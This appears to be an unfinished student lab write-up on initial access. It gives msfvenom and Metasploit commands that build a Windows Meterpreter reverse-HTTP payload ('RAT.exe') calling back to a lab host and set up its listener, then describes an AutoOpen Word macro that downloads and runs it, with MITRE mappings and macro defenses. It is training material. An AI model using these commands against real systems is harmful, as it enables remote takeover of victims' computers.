# Initial Access and Execution Techniques

## Overview

After completing this lab, I was able to:

- Create and embed malicious macros in Microsoft Office documents to deliver payloads.
- Backdoor legitimate Windows executables to maintain remote access.
- Use compromised credentials with Metasploit's PsExec module to establish remote access.
- Enumerate a compromised Windows host using Meterpreter and identify information that could assist with lateral movement.
- Establish access through Remote Desktop Protocol (RDP) using compromised credentials.
- Document each technique with command output, screen recordings, and explanations of its value to an attacker.

## Task 1

### Commands

```bash
# Create the RAT payload
msfvenom -p windows/meterpreter/reverse_http LHOST=10.0.17.44 LPORT=6666 -f exe > RAT.exe
```

```bash
# Start Metasploit
msfconsole -q

# Configure the listener
use exploit/multi/handler
set payload windows/meterpreter/reverse_http
set LHOST 10.0.17.44
set LPORT 6666
exploit -j
```
video:

"insert video"

To access the shell once its connected 
```bash
sessions
sessions <current session number>
shell
```

## How This Macro Achieves Code Execution

The `AutoOpen` macro causes Microsoft Word to automatically execute the VBA code when the document is opened. Once the macro runs, it downloads `RAT.exe` from the Kali machine, saves the executable to the document directory, and then launches the file.

## MITRE ATT&CK Technique IDs

This attack uses several MITRE ATT&CK techniques:

- **T1566.001 – Phishing: Spearphishing Attachment**  
  The malicious Word document is used as the delivery method.

- **T1204.002 – User Execution: Malicious File**  
  Execution begins when the user opens the malicious document.

- **T1059.005 – Command and Scripting Interpreter: Visual Basic**  
  VBA is used to execute the macro code within Microsoft Word.

- **T1105 – Ingress Tool Transfer**  
  The macro downloads `RAT.exe` from a remote system onto the victim machine.

## Questions

### Why is the `AutoOpen` macro name significant?

`AutoOpen` is a special Microsoft Word macro name that causes the associated VBA code to run automatically when the document is opened. This removes the need for the user to manually start the macro after opening the file.

### What defensive measures can organizations implement to block macro-based attacks?

Organizations can use Group Policy to restrict or disable macros across Microsoft Office applications. Macros should only be allowed when they are specifically required, and organizations can further reduce risk by permitting only trusted or digitally signed macros.